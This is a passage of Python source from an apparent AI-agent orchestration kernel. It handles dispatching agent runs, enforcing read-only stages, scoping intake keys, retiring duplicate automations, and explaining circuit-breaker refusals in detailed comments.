        a guess, and the corpus says 263 of the failures were one permission fault and 40 were one
        route timeout. The decision model is still asked when the log says nothing a rule can
        classify: a guess labelled as a guess beats silence.
        """
        r = self.wconn.execute("SELECT log_path, failure_class FROM runs WHERE task_id=? AND status IN "
                               "('failed','timeout') AND log_path IS NOT NULL ORDER BY started_at DESC LIMIT 1",
                               (task_id,)).fetchone()
        recorded = (r["failure_class"] if r else None)
        if recorded and recorded != "unknown":
            _, evidence = failure.classify_log(r["log_path"])
            return f"\nMeasured cause: {recorded}" + (f" — {evidence}" if evidence else "") + "."
        try:
            tail = Path(r[0]).read_text(errors="replace")[-6000:] if r else ""
        except OSError:
            tail = ""
        a = self._ask("triage", f"Log of a failed agent run:\n{tail}", {"cause": choice(
            "What most likely made this run fail?", FAILURE_CAUSES)}) if tail else None
        if a is None:
            return ""
        cause, conf = picked(a["cause"])
        return f"\nLikely cause (decision model, {conf:.0%}): {cause}: {FAILURE_CAUSES.get(cause, '')}."

    # ── push mode ─────────────────────────────────────────────────────────
    def run_driver(self, claimed: Claimed, driver_name: str) -> dict:
        drv = drivers.get(self.home, driver_name)
        brief = briefs.load(self.home, claimed.run["id"])
        workdir = claimed.node.get("workdir")
        trusted = drv.read_only_enforced and self.config["planner"].get("trust_harness_read_only")
        guard = (vocab.POSTURE[claimed.run["kind"]] == "observe" and workdir and Path(workdir).is_dir()
                 and self.config["planner"]["enforce_read_only"] and not trusted
                 and not claimed.brief_dir.resolve().is_relative_to(Path(workdir).resolve()))
        ignore = list(self.config["planner"].get("guard_ignore") or [])
        before = staleness.snapshot(Path(workdir), ignore) if guard else None

        def alive() -> bool:  # the harness is still working: keep its lease (a dead dispatcher stops renewing)
            try:
                self.work.heartbeat(claimed.run["id"])
                return True
            except TransitionError:  # the agent already submitted, or the run was swept: stop the harness
                return False
        out = drivers.run(self.home, drv, brief, claimed.token, alive=alive, isolation=self.isolation)
        if out.get("usage"):
            self.work.set_run_usage(claimed.run["id"], **out["usage"])
        changed = staleness.changes(before, staleness.snapshot(Path(workdir), ignore)) if guard else []
        breach = (f"{claimed.run['kind']} run modified the working directory (must be read-only): "
                  + ", ".join(changed[:5]) + (f" and {len(changed) - 5} more" if len(changed) > 5 else ""))
        if self.work.get_run(claimed.run["id"])["status"] != "running":  # the agent submitted itself (pull-in-push)
            if changed:  # too late to discard the result: record it where audits and retros see it
                with write_txn(self.wconn):
                    self.work._event("task", claimed.node["id"], None, None, f"read-only breach: {breach}",
                                     actor=f"emp:{claimed.employee['id']}" if claimed.employee else None)
            post = self.post_execute(claimed.node["parent_id"]) if claimed.run["kind"] == "execute" else {}
            return {"stage": claimed.run["kind"], "submitted_by_agent": True, "breach": [breach] if changed else None,
                    **post, "work": self.work.work_of(claimed.node["id"])}
        if changed:
            return self._contract_breach(self.work.get_run(claimed.run["id"]), [breach], out, out["exit_code"])
        if out.get("envelope") is None:
            # The body produced no envelope. A harness that printed its answer but never wrote the
            # file — the observed failure is a body that reasons its way to `holon_submit` and then
            # keeps exploring until the timeout takes it — leaves the run with nothing at all, so
            # the stage is recycled with no record of what it tried. Record the stall: a kernel
            # event says so, surfaced to the Chair, and a guard test below keeps it from regressing.
            self.work._event("run", claimed.run["id"], None, None,
                            "no envelope: the body produced no result (kept exploring until its "
                            "budget ran out); its output is in driver.log",
                            actor=f"emp:{claimed.employee['id']}" if claimed.employee else None)
        return self.submit(claimed.run["id"], out["envelope"], out["exit_code"], driver_output=out)

    def export_department(self, dept: str, dest: str) -> dict:
        """G12: write one department's archive (see execution/portability.py)."""
        from holon.execution import portability
        d = self.org.dept(dept)
        return portability.export_department(self, d["id"], dest)

    def import_department(self, archive: str) -> dict:
        """G12: create a department from an archive (see execution/portability.py)."""
        from holon.execution import portability
        return portability.import_department(self, archive)

    def intake_file(self, key: str, title: str, intent: str, *, dept: str | None = None,
                    task_class: str | None = None, risk: str = "normal",
                    acceptance: str | None = None, priority: int = 3) -> dict:
        """File work with an **intake key** — G4, the Chair-key-free external intake.

        A scanner in a venture pool has no Holon identity, so before this every lead it
        found stopped at the Chair. This is the credential that ends that stop, and it is
        scoped three ways so it is never a second Chair key:

        1. **One department.** The key names its own; filing anywhere else is refused,
           and the refusal names the department it tried.
        2. **A grade floor the Chair sets per department.** A key at G1 cannot file an
           irreversible job (G4) or anything the floor puts above it.
        3. **The task classes the key may file**, so a key for `lead` does not file
           `objective`.

        The filed work is a normal root node: it enters the work graph, is planned,
        approved, executed and verified like anything else. The key only *files*; it
        never approves and never decides.
        """
        p = self.auth.intake_principal(key)
        target = dept or p.dept_id
        if not target:
            raise PermissionError("an intake key must name the department it files into")
        if target != p.dept_id:
            raise PermissionError(f"an intake key for {p.dept_id} cannot file into {target}")
        if p.task_classes and task_class and task_class not in p.task_classes:
            raise PermissionError(f"an intake key for {p.dept_id} may not file task class "
                                   f"{task_class!r} (it may file: {', '.join(p.task_classes)})")
        # the floor: the Chair's per-department limit, and the risk's own floor
        risk_floor = grading.RISK_FLOOR.get(risk, 1)
        limit = grading.parse_grade(p.floor) if isinstance(p.floor, str) else 1
        if risk_floor > limit:
            raise PermissionError(f"an intake key for {p.dept_id} has floor {p.floor}; "
                                   f"this job is {risk} (floor G{risk_floor})")
        d = self.org.dept(target)
        work = self.work.add_work(title, intent, dept=d["id"], task_class=task_class, risk=risk,
                                   acceptance=acceptance, priority=priority, source="intake",
                                   requested_by=p.actor, expand=True)
        return work

    def chair_channels(self) -> set[str]:
        """The Chair's channel identities (H8): '<platform>:<user id>' refs, e.g. 'telegram:123456'.
        A runtime that fronts a channel (a gateway) may run Chair commands only for a message from
        one of these identities; the broker allowlist still forbids every Chair command, so an agent
        cannot reach that path."""
        return set(self.config.get("chair", {}).get("channels") or [])

    def prepare_dispatch(self, employee_id: str, stage: str | None = None, task_id: str | None = None) -> dict | None:
        """H6: claim a stage and hand an external supervisor everything it needs to run the body
        itself — the driver's rendered command, the run's environment, the brief, policy.json and the
        run token — without spawning anything. The supervisor hands the finished body back with
        `finish_run` (CONTRACT §12). The claim, lease and concurrency rules are exactly dispatch's."""
        emp = self.org.employee(employee_id)
        claimed = self.claim(stage, employee_id, emp["driver"], task_id, max_running=emp["max_concurrency"])
        if claimed is None:
            return None
        drv = drivers.get(self.home, emp["driver"])
        brief = briefs.load(self.home, claimed.run["id"])
        cmd, cwd = drivers.render(drv, brief)
        env = {**drivers.run_env(self.home, brief, claimed.token,
                                 self.isolation.get("broker") if self.isolation else None), **drv.env}
        return {"run": claimed.run["id"], "stage": brief["stage"], "task": brief["task_id"],
                "employee": employee_id, "driver": drv.name, "command": cmd, "cwd": cwd,
                "env": env, "timeout_s": drv.timeout_s, "brief_md": brief["brief_md"],
                "result_path": brief["result_path"], "policy_json": str(claimed.brief_dir / "policy.json"),
                "lease_until": claimed.run["lease_until"],
                **({"isolation": {"agent_user": self.isolation["agent_user"],
                                   "runner": self.isolation.get("runner")}} if self.isolation else {})}

    def finish_run(self, run_id: str, exit_code: int = 0) -> dict:
        """H6: a supervisor hands a finished body in. This process is the kernel's short Python
        process: it salvages result.json (a missing or invalid result is a contract breach, exactly
        as in push mode), submits it, and runs what follows — machine checks, then the judge."""
        run = self.work.get_run(run_id)
        if run["status"] != "running":
            raise TransitionError(f"run {run_id} is '{run['status']}' (nothing to finish)")
        return self.submit(run_id, None, exit_code)

    def dispatches(self, limit: int = 20, dept: str | None = None) -> list[dict]:
        """The dispatch ledger, read: what every dispatch did, and why it refused.

        The OUTCOME of a dispatch is a row, written by the heartbeat before it spawns the
        child -- because the child may die before it can write anything. This is the read
        side of that, and it is the answer to the question the instance could not answer
        before: *what are the agents doing, and why are they not doing more?*

        Measured live 2026-11-12, an hour after the ledger existed: 3 dispatches and 129
        refusals, every refusal saying the same thing -- "the work it could claim is
        backing off after repeated failures". Nothing on any surface had said that.
        """
        out: list[dict] = []
        # The department filter is applied BEFORE the limit, in SQL. Filtering after the fact
        # means the limit has to be guessed: `LIMIT limit*6` returns fewer than asked whenever
        # the last six rows are another department's, which is exactly what a reader asking
        # "what did OSS-GROWTH do?" gets on a busy instance.
        #
        # And the employee and department come from the JOIN, not from one `org.employee()`
        # call per row: the ledger's reader is the thing an operator asks when they want to
        # know what the organisation is doing, and a query that costs a lookup per row stops
        # being usable at the size the ledger actually reaches.
        cols = ("d.id, d.schedule_id, d.employee_id, d.stage, d.spawned_at, d.finished_at, "
                "d.outcome, d.why, d.run_id, e.name AS employee, p.slug AS dept")
        if dept:
            ids = [e["id"] for e in self.org.employees(dept)]
            if not ids:
                return []
            marks = ",".join("?" * len(ids))
            rows = self.wconn.execute(
                f"SELECT {cols} FROM dispatches d LEFT JOIN employees e ON e.id = d.employee_id "
                f"LEFT JOIN departments p ON p.id = e.dept_id "
                f"WHERE d.employee_id IN ({marks}) ORDER BY d.spawned_at DESC LIMIT ?",
                (*ids, int(limit))).fetchall()
        else:
            rows = self.wconn.execute(
                f"SELECT {cols} FROM dispatches d LEFT JOIN employees e ON e.id = d.employee_id "
                f"LEFT JOIN departments p ON p.id = e.dept_id "
                f"ORDER BY d.spawned_at DESC LIMIT ?", (int(limit),)).fetchall()
        return [dict(r) for r in rows]

    def breaker_check_for(self, failure_class: str) -> str | None:
        """The `[checks.class]` entry whose passing re-arms a gate for this failure class.

        A gate is only useful if something can clear it, and the repair is a CHECK, not time: the
        class-blind ladder waited longer, which cannot fix a harness that fails the same way every
        run. Returns None unless the config names a class AND that name resolves to a real
        `[checks.class]` entry -- a gate naming a check that does not exist would re-arm on nothing.
        """
        if not failure_class:
            return None
        name = (self.config.get("breaker", {}).get("class_checks", {}) or {}).get(failure_class)
        if not name:
            return None
        if name not in (self.config.get("checks", {}).get("class", {}) or {}):
            return None
        return name

    def schedule_gated(self, schedule_id: str) -> bool:
        """Is this schedule stopped by the breaker? The tick's dispatch loop asks, through ONE reader.

        A recurring schedule's operation is keyed by `template:<template_id>`, while a wake advance
        is keyed by `schedule:<schedule_id>` -- so asking one let a schedule gated on the other keep
        firing. Both are asked here, and a missing breaker means nothing is gated.
        """
        if self.work.breaker is None:
            return False
        keys = self.gated_subject_keys("operation", schedule_id)
        row = self.wconn.execute("SELECT template_id FROM schedules WHERE id=?",
                                 (schedule_id,)).fetchone()
        if row and row["template_id"]:
            keys.append(breaker.subject_key("template", row["template_id"]))
        keys.append(breaker.subject_key("schedule", schedule_id))
        for key in dict.fromkeys(keys):
            if self.work.breaker.is_gated_at_any_stage(key):
                return True
        return False

    def duplicate_automations(self) -> list[dict]:
        """R1: which automations are the same job twice — the shared rule, with the keep/retire split.

        `automations.duplicate_groups` computes the grouping doctor reports; this resolves it into a
        keep/retire decision for the one case where the decision is a rule, and flags the case where
        it is not. `same_firing` (same job, same clock) is unambiguous: keep one, retire the rest.
        `same_purpose` (different jobs, one purpose) carries NO proposal -- doctor's own text says
        both may be wanted, so which one survives is a judgement.

        THE KEEPER IS CHOSEN BY MERIT, NOT BY POSITION. The first version kept the first ref in the
        group, and `list_all` sorts oldest-first -- which on the live estate meant keeping the STALE
        row and retiring the WORKING one: the `research` and `retro` wake pairs are each an old
        `enabled=0` row beside a newer `enabled=1` row, so "oldest wins" would have switched a live
        wake off and left the dead one. So the ranking is: (1) in service (`enabled=on`) over not,
        (2) furthest along the lifecycle, (3) most recent next-fire. A pair where one is disabled
        keeps the enabled one, which is what an operator means by "the live one".
        """
        from holon.execution import automations as _auto
        meta = {r["ref"]: r for r in _auto.list_all(self)}

        def _rank(ref: str):
            r = meta.get(ref) or {}
            adopted = r.get("tier") == "adopted"
            enabled = 0
            if adopted:
                enabled = 1 if r.get("state") not in ("off", "unknown") else 0
            else:
                enabled = 1 if r.get("state") == "on" else 0
            lc = None
            if self.lifecycle is not None:
                for kind in vocab.AUTOMATION_KINDS:
                    row = self.lifecycle.row(kind, ref)
                    if row is not None:
                        lc = row["state"]
                        break
            rank = {"production": 3, "testing": 2, "proposed": 1}.get(lc or "", 0)
            return (enabled, rank, r.get("next") or "", ref)

        groups = []
        for g in _auto.duplicate_groups(self):
            if g["kind"] != "same_firing":
                groups.append(dict(g, keep=[], retire=[]))
                continue
            refs = sorted(g["refs"], key=_rank, reverse=True)
            groups.append(dict(g, keep=[refs[0]], retire=refs[1:]))
        return groups

    def dedup_plan(self) -> dict:
        """What `lifecycle dedup` WOULD retire, with the reason per row. Nothing is written."""
        proposals = []
        for g in self.duplicate_automations():
            if g["kind"] != "same_firing":
                continue
            for ref in g["retire"]:
                proposals.append({
                    "ref": ref, "kind": "same_firing", "job": g["job"], "clock": g["clock"],
                    "keep": g["keep"][0], "reason": "same job at the same clock",
                })
        return {"proposals": proposals,
                "groups": [g for g in self.duplicate_automations() if g["kind"] == "same_firing"],
                "ambiguous": [g for g in self.duplicate_automations() if g["kind"] != "same_firing"]}

    def dedup_apply(self, *, actor: str) -> dict:
        """Retire the redundant extras. Chair only, idempotent, reversible (`retired -> testing`).

        Retiring an automation is a lifecycle transition, so the actor rule is the one
        `lifecycle retire` follows — the kernel may PROPOSE, only the Chair may APPLY. Rows already
        retired (or not declared at all) are skipped rather than failing, which is what makes a second
        apply a no-op: the deduplication is a convergence, not a one-way door.
        """
        if actor != vocab.CHAIR:
            raise PermissionError(
                f"only the Chair may retire a redundant automation (tried {actor!r}); "
                "`lifecycle dedup` reports what it would do for anyone")
        if self.lifecycle is None:
            return {"retired": [], "skipped": [], "reason": "no lifecycle table on this instance"}
        retired, skipped = [], []
        for p in self.dedup_plan()["proposals"]:
            ref = p["ref"]
            row = (self.lifecycle.row("operation", ref)
                   or self.lifecycle.row("wake", ref)
                   or self.lifecycle.row("adopted", ref))
            if row is None:
                # Nothing to retire: a schedule no lifecycle row governs is already inert for firing
                # purposes (`_retired_automations` reads the lifecycle table, not the schedules table).
                skipped.append({"ref": ref, "why": "no lifecycle row"})
                continue
            if row["state"] == "retired":
                skipped.append({"ref": ref, "why": "already retired"})
                continue
            self.lifecycle.set_state(row["kind"], ref, "retired", actor=actor,
                                     note=f"duplicate of {p['keep']}: {p['reason']}")
            self.work._event("automation", ref, None, None,
                             f"dedup: retired as a duplicate of {p['keep']} ({p['reason']})",
                             actor=actor)
            retired.append(ref)
        return {"retired": retired, "skipped": skipped}

    def _retired_automations(self) -> list[str]:
        """Which automation refs must not fire: `retired`, and `proposed` before it is live.

        A `proposed` automation is declared and NOT tested -- `declare()` starts there -- so one must
        wait for the Chair's testing → production flip, not fire. The first version selected
        `retired` only, so a declared-but-untested automation ran. The tick's report says which.
        """
        rows = self.lifecycle.by_state("retired") + self.lifecycle.by_state("proposed")
        return [r["ref"] for r in rows if r.get("kind")]

    def _rearm_gated(self, subject: str, check_name: str) -> None:
        """A named check passing is what clears a gate: one probe run, not a longer wait.

        The gate's OWN statement of what must be repaired is binding -- another check passing proves
        nothing about this one, and re-arming on it would let an unrelated green release a subject
        whose fault is still there.
        """
        if self.work.breaker is None:
            return
        # Read the gate's OWN statement of what must be repaired, off the row it wrote.
        # Try the name as given, then the two keys a subject may be filed under. The RESOLVED key
        # is what must be probed -- probing the raw name opens nothing, which is the bug this
        # assignment fixed: the lookup found the row and then released a different string.
        #
        # AND AT THE STAGE THE GATE NAMES, NOT ONLY `execute`. Found by the 2026-11-24 Hydrogen
        # review: this method looked its row up at a hardcoded `"execute"` in three places, so a
        # gate recorded on any other stage could never be FOUND -- let alone released. Measured on
        # the live estate the same day: 50 gates, **39 at a stage other than `execute`** (research
        # 12, retro 8, plan 8, approve 8, repair 2, verify 1). A third lock, independent of the two
        # the pack already named (a blank `check_id` and an empty `guards` table): clearing the
        # first two would still have left 39 of 50 releases unreachable.
        #
        # The stage comes off the row, so the reader consults the population its writer recorded --
        # which is the recurring shape in this file, and the one this round finally sees in the
        # code rather than only in the config.
        row = None
        key = None
        stage = None
        for cand in (subject, f"work:{subject}", breaker.subject_key("template", subject),
                     breaker.subject_key("schedule", subject)):
            if not cand:
                continue
            for st in _GATE_STAGES:
                found = self.work.breaker.gate(cand, st)
                if found is not None:
                    row, key, stage = found, cand, st
                    break
            if row is not None:
                break
        if row is None:
            return
        want = row["check_id"] if "check_id" in row.keys() else None
        if want and want != check_name:
            return
        self.work.breaker.enter_probing(key, stage, check_passed=True,
                                        check=check_name)

    def is_gated(self, kind: str, ref: str) -> bool:
        """Is this automation stopped by the breaker? Lenient where a question is asked.

        NAMING a key is strict (`subject_key_for` raises for a row that is not there); ASKING about
        one is not -- "no such automation" and "not stopped" are the same answer to this question,
        and raising here made any status surface crash on a lifecycle row whose subject was deleted.
        """
        if self.work.breaker is None or self.lifecycle is None:
            return False
        for key in self.gated_subject_keys(kind, ref):
            if self.work.breaker.is_gated_at_any_stage(key):
                return True
        return False

    def _automation_state(self, task_id: str) -> str | None:
        """The lifecycle state governing a TASK: `production`, `testing`, ... or None.

        A task belongs to a work, and a work is either a stage of an OPERATION's template (whose
        lifecycle row is keyed by the schedule id) or an ordinary work. Both resolve through
        `lifecycle.subject_key_for`, which is the one place that knows the mapping. None means no
        lifecycle row governs this task -- the common case, and not an error: it is opt-in.
        """
        if self.lifecycle is None:
            return None
        # A schedule or adopted id is not a task at all, so the tasks lookup must not be the entry
        # point: the tick holds `sch_...` and the registry holds `auto_...`.
        for kind in vocab.AUTOMATION_KINDS:
            try:
                direct = self.lifecycle.state_of(kind, task_id)
            except Exception:
                direct = None
            if direct:
                return direct
        row = self.wconn.execute("SELECT id, parent_id FROM tasks WHERE id=?",
                                 (task_id,)).fetchone()
        if row is None:
            return None
        work_id = row["parent_id"] or row["id"]
        wr = self.wconn.execute("SELECT requested_by FROM tasks WHERE id=?",
                                (work_id,)).fetchone()
        if wr is None:
            return None
        req = wr["requested_by"] or ""
        if req.startswith("recurring:"):
            template = req[len("recurring:"):]
            sched = self.wconn.execute(
                "SELECT id FROM schedules WHERE template_id=?", (template,)).fetchone()
            if sched is None:
                return None
            try:
                return self.lifecycle.state_of("operation", sched["id"])
            except Exception:
                return None
        return None

    def gated_subject_keys(self, kind: str, ref: str) -> list[str]:
        """Every breaker subject key that names this automation -- ONE translator, not two.

        An operation is a TEMPLATE that fires, so it is keyed by the template and by the schedule
        that fires it; a wake advance is keyed by the schedule; an adopted unit by its unit. The
        SQL reader and the Python reader both ask here, because when they each built their own the
        two disagreed about which population "stopped" meant.
        """
        keys: list[str] = []
        # ASKING IS LENIENT. An operation whose schedule was deleted still has a template key,
        # and a caller asking "is this stopped?" must get an answer rather than an exception --
        # that is the whole of round 39's rule, and `subject_key_for` is deliberately strict
        # because NAMING a key for a row that does not exist is a different act.
        try:
            keys.append(lifecycle.subject_key_for(self.wconn, kind, ref))
        except Exception:
            pass
        if kind == "operation":
            # BOTH NAMES -- but only for a schedule that EXISTS. Adding `schedule:<ref>`
            # unconditionally meant a key for a schedule nothing holds, and asking about a deleted
            # schedule then matched nothing and read as "not gated" for the wrong reason.
            got = self.wconn.execute("SELECT id FROM schedules WHERE id=?", (ref,)).fetchone()
            if got is not None:
                keys.append(f"schedule:{ref}")
                for r in self.wconn.execute(
                        "SELECT id FROM schedules WHERE template_id=?", (ref,)):
                    keys.append(f"schedule:{r[0]}")
        if not keys:
            return []
        return list(dict.fromkeys(keys))

    def _gated_modes(self, backed: list[str]) -> set[str]:
        """Which failure MODES the breaker is holding, from a `backed_off()` result.

        `backed_off()` unions the class-blind ladder WITH the breaker's gated subjects, so a refusal
        built from it alone cannot tell "wait longer" from "stopped". Naming the wrong cause is
        worse than naming none: it sends an operator to wait for a stop that waiting cannot lift.
        """
        # The gated SUBJECTS are named in `backed` (task ids), and their modes live on the gate
        # rows -- so the mode is read from the table, not parsed out of an id. Parsing ids is what
        # made the first version return an empty set for a subject that was plainly gated.
        modes: set[str] = set()
        if self.work.breaker is None:
            return modes
        for t in backed or []:
            t = str(t)
            # An entry may be a TASK id or a subject key. `backed_off()` emits task ids, but a
            # caller that already holds `work:w1` must not have it looked up as a task and
            # silently dropped -- that is how the first version returned an empty set for a
            # subject that was plainly gated.
            if ":" in t:
                pairs = [(t, None)]
            else:
                # A BARE ID IS A WORK ID. `backed_off()` emits task ids, but a caller holding
                # `w1` means the work -- and trying only the task lookup made the mode invisible
                # for exactly the input the refusal path passes.
                pairs = breaker.subject_keys_for(self.wconn, t) or [(f"work:{t}", None)]
            for key, _stage in pairs:
                for stg in dict.fromkeys([_stage or "execute", "execute"]):
                    row = self.work.breaker.gate(key, stg)
                    if row is not None:
                        mode = row["mode"] if "mode" in row.keys() else None
                        if mode:
                            modes.add(mode)
        return {m for m in modes if m in vocab.FAILURE_MODES} or modes

    def _gate_holding_this_body(self, employee_id: str, stage: str | None,
                                backed: set | None = None) -> set[str]:
        """The failure MODES of the gate that actually refused THIS body's dispatch, or empty.

        ONE QUESTION, ONE ANSWER, TWO CALLERS. `backed_off()` is the ESTATE's gated set, so "a gate
        exists somewhere" is almost always true and is nobody's cause: MEASURED LIVE 2026-11-24, 37
        subjects holding 244 tasks made 336 refusals in 30 minutes all read "held by the circuit
        breaker" while 439 tasks were claimable once the gates were subtracted.

        The question is a COMPARISON, and it needs a stage: with the gates subtracted this body has
        claimable work, and without them it has none. Only then did the gate refuse THIS dispatch --
        and only then may a sentence name it, WITH its mode, because the mode is the repair.

        `stage=None` means the caller does not know which stage it dispatched for, and an
        undecidable question returns the empty set rather than an estate-wide guess. That is why
        `_refusal_reason` takes the stage: it used to answer this without one, and the answer was
        "no claimable work" for a body a gate was holding.
        """
        backed = set(self.backed_off()) if backed is None else set(backed)
        modes = self._gated_modes(backed)
        if not modes:
            return set()
        if self._claimable_for(employee_id, stage, backed):
            return set()          # the gate left this body free work: it is not the cause
        return modes if self._claimable_for(employee_id, stage, set()) else set()

    def _refusal_sentence(self, emp: dict, employee_id: str, stage: str | None,
                          why: str) -> str:
        """Finish a refusal sentence, naming the circuit breaker ONLY IF IT HELD THIS BODY.

        `backed_off()` is the ESTATE's gated set, not this employee's, so the arm that used to
        live here fired whenever ANY subject anywhere was gated: MEASURED LIVE 2026-11-24, 37
        subjects holding 244 tasks made 336 refusals in 30 minutes all read "the only work it
        could claim is held by the circuit breaker", naming nine probation and paused employees,
        while 439 tasks were claimable once the gates were subtracted. The sentence sent an
        operator to the breaker for a refusal the breaker had not caused.

        The narrow question is the one `_claimable_for` already answers for the wake arm: is
        there a ready task in this employee's stages that is NOT held? If there is, the gate did
        not refuse this dispatch and must not be named as though it had.
        """
        backed_now = set(self.backed_off())
        # THE NARROW QUESTION IS `_gate_holding_this_body`'s, NOT THIS FUNCTION'S. It compares the
        # with-gates answer against the without-gates one and returns the modes only when the gate
        # is what removed this body's work; `_refusal_reason` asks it the same question with the
        # same stage, so the two arms cannot disagree about whether a gate was the cause.
        gated_now = self._gate_holding_this_body(employee_id, stage, backed_now)
        narrowed = self._claimable_for(employee_id, stage, backed_now)
        if gated_now:
            if "circuit breaker" not in why:
                return ("the only work it could claim is held by the circuit breaker "
                        f"({', '.join(sorted(gated_now))})")
            return why
        if not narrowed:
            # SAY WHETHER THE BREAKER WAS EVEN IN THE ROOM. This branch is reached whenever the
            # employee's own queue held nothing claimable -- which is usually just an empty queue --
            # and it hardcoded "once the circuit breaker's holds are subtracted" whether or not any
            # subject was gated. With 57 gates on the live estate the phrase was usually true by
            # accident, and with none gated it asserted a hold nobody made. MEASURED 2026-11-24 by
            # the autonomy-pack reviewer, then reproduced synthetically: an employee with no claimable
            # work and an estate with ZERO gates was told no ready stage was free "once the circuit
            # breaker's holds are subtracted". An unactionable cause for an actionable emptiness sends
            # the operator to the breaker to fix something the breaker did not do.
            # AND DO NOT NAME THE BREAKER WHEN IT HOLDS NOTHING. A sentence that says
            # "nothing is breaker-held right now" still tells the reader to go look at the breaker.
            # The empty queue is the whole finding; say only that.
            return (f"{why}; no ready {stage or 'requested'} stage is free for this employee")
        return why

    def _refusal_reason(self, emp: dict, employee_id: str, stage: str | None = None) -> str:
        """WHY a dispatch found nothing -- in words, naming the cause.

        Four different refusals used to print one line, and the reader could not tell a
        department starved of BUDGET from one starved of WORK -- which need opposite
        responses. Measured 2026-11-12: `oss-growth` was over its daily cap and could claim
        nothing, and the instance said `nothing to do for emp_...`, the same line it prints
        when there is genuinely no work.

        The causes are already computed a few lines above every claim, so naming them costs
        one function and one line per cause.

        `stage` IS WHAT MAKES THE BREAKER QUESTION DECIDABLE. Without it this arm asked
        `_gated_modes` -- "does a gate exist anywhere" -- and inverted the answer: `if backed and
        not modes` appended the LADDER sentence only when NO gate existed, and appended NOTHING
        when one did, so a body a gate was holding was told "no claimable work". MEASURED
        2026-11-25: three guards that predate `c82f2c2` were red on the pristine tree for exactly
        this -- `test_a_breaker_gate_is_named_in_the_refusal`, `test_the_mode_is_named_not_just_the_word`,
        `test_unlimited_leaves_the_refusal_naming_the_mode` -- each got "no claimable work" where a
        gate with a mode was holding the work. `c82f2c2` moved the naming into `_refusal_sentence`
        and left the guards of the old contract red.
        """
        why = []
        if emp["dept_id"] in set(self.over_budget()):
            cap = self.budget(emp["dept"])
            use = self.budget_usage(emp["dept_id"])
            attempts = cap.get("max_runs_per_dept_per_day") or 0
            results = cap.get("max_results_per_dept_per_day") or attempts
            # NAME THE NUMBER THAT REFUSED. A refusal that says "over its daily run cap (3 of
            # 3)" when the 3 were three crashes and no work was delivered is a sentence that
            # points at the wrong lever: the operator would raise the cap, and the right move
            # was to fix the crash.
            if results and use["results_last_24h"] >= results:
                why.append(f"{emp['dept']} has delivered its allowance for the day "
                           f"({use['results_last_24h']} of {results} results)")
            if attempts and use["runs_last_24h"] >= attempts:
                why.append(f"{emp['dept']} has used its daily attempt ceiling "
                           f"({use['runs_last_24h']} of {attempts} runs started)")
        if emp["dept_id"] in set(self.smoke_blocked()):
            why.append(f"{emp['dept']}'s smoke checks are failing")
        backed = set(self.backed_off())
        # THE GATE IS NAMED HERE, WITH ITS MODE, AND ONLY WHEN IT HELD THIS BODY. The arm used to
        # read `if backed and not self._gated_modes(backed)`, which is the LADDER's condition: it
        # fired only when no gate existed at all, so the commonest refusal on a gated estate --
        # a body whose only work is gated -- got the fallback sentence and named no cause. The
        # decision is `_gate_holding_this_body`'s, the same one `_refusal_sentence` uses, so the
        # two arms cannot disagree; this one needs the stage to ask it, which is why the parameter
        # exists. MEASURED 2026-11-25: 'no claimable work' where the gate held `template:tpl_x` at
        # `execute` with mode `efficacy`.
        held = self._gate_holding_this_body(employee_id, stage, backed)
        if held:
            why.append("the only work it could claim is held by the circuit breaker "
                       f"({', '.join(sorted(held))})")
        elif backed and self.work.breaker is None:
            # AND ONLY WHEN THE LADDER IS THE SOURCE. With the breaker armed `backed_off()` returns
            # `gated_task_ids` and the ladder is never consulted, so a non-empty `backed` whose
            # gates are not this body's cause means "the gates hold work, none of it yours" --
            # calling that "backing off after repeated failures" names a mechanism that did not run.
            why.append("the work it could claim is backing off after repeated failures")
        if not why:
            running = self.wconn.execute(
                "SELECT count(*) FROM runs WHERE employee_id=? AND status='running'",
                (employee_id,)).fetchone()[0]
            if running >= (emp["max_concurrency"] or 1):
                why.append(f"it already has {running} run(s) in flight "
                           f"(max {emp['max_concurrency']})")
        return "; ".join(why) or "no claimable work"

    def dispatch(self, employee_id: str, stage: str | None = None, task_id: str | None = None,
                 dispatch_id: str | None = None) -> dict | None:
        emp = self.org.employee(employee_id)
        # The ledger's promise is "the outcome of every dispatch is a ROW". The background path
        # honours it -- `_spawn_dispatch` calls `begin_dispatch` and hands the id to the child
        # that fills in the outcome -- but the FOREGROUND path called `dispatch()` with no id,
        # and `record_dispatch(None, ...)` returns at its first line: **no row at all**, not even
        # a refusal. So `holon tick --foreground` -- the path a person runs by hand when the
        # instance is stuck, and the path every test takes -- left `holon dispatches` empty, the
        # doctor's `dispatch.dead` check with nothing to see, and the AOS liveness check with no
        # `last_run`, exactly when a person asked "what are the agents doing?" by hand. The row is
        # created here, so the ledger's completeness stops depending on which path the tick took.
        if not dispatch_id:
            dispatch_id = self.begin_dispatch(None, employee_id, stage)
        try:
            return self._dispatch(emp, employee_id, stage, task_id, dispatch_id)
        except Exception as e:
            # A dispatch that DIES is a row whose outcome says so, whatever path it took: the
            # heartbeat's own crash handler writes it for the background path, and this is the
            # same promise for the foreground one.
            self.record_dispatch(dispatch_id, "crashed", f"{type(e).__name__}: {e}")
            raise

    def _dispatch(self, emp: dict, employee_id: str, stage: str | None, task_id: str | None,
                  dispatch_id: str) -> dict | None:
        # A WAKE honours the BACKOFF. Measured 2026-11-12: the backoff gated the script lane
        # (this file's tick) and a board view, but NOT the wake path — so a body woken every
        # fifteen minutes re-claimed the same failing task immediately, and one task carried
        # FIFTEEN runs while the schedule looked healthy. A stage whose runs keep failing waits
        # 10 minutes, then 20, then 40; a wake that ignores that wait is not a wake, it is a
        # retry loop with a clock on it.
        if task_id is None:
            backed = set(self.backed_off())
            if backed and not self._claimable_for(employee_id, stage, backed):
                # THE SAME TWO HELPERS THE CLAIM ARM USES, IN THE SAME ORDER. This arm built its own
                # sentence from `_gated_modes` alone, so it named the breaker whenever ANY subject
                # anywhere was gated -- MEASURED LIVE 2026-11-24, 5,335 refusals told a body woken
                # for a GATED subject to "wait longer", and the mirror error survived here after the
                # claim arm was fixed: a gate on another body's work was named as this body's cause.
                # `_refusal_reason` then `_refusal_sentence` is one decision with one narrow
                # question, and both arms now call it. Two paths, one sentence: the shape that has
                # produced most of this ledger's defects.
                why = self._refusal_reason(emp, employee_id, stage)
                why = self._refusal_sentence(emp, employee_id, stage, why)
                self.record_dispatch(dispatch_id, "refused", why)
                return {"stage": stage, "dispatched": False, "why": why}
        # checked inside the claim's transaction: two wakes due in one tick must not both start
        claimed = self.claim(stage, employee_id, emp["driver"], task_id, max_running=emp["max_concurrency"])
        if claimed is None:
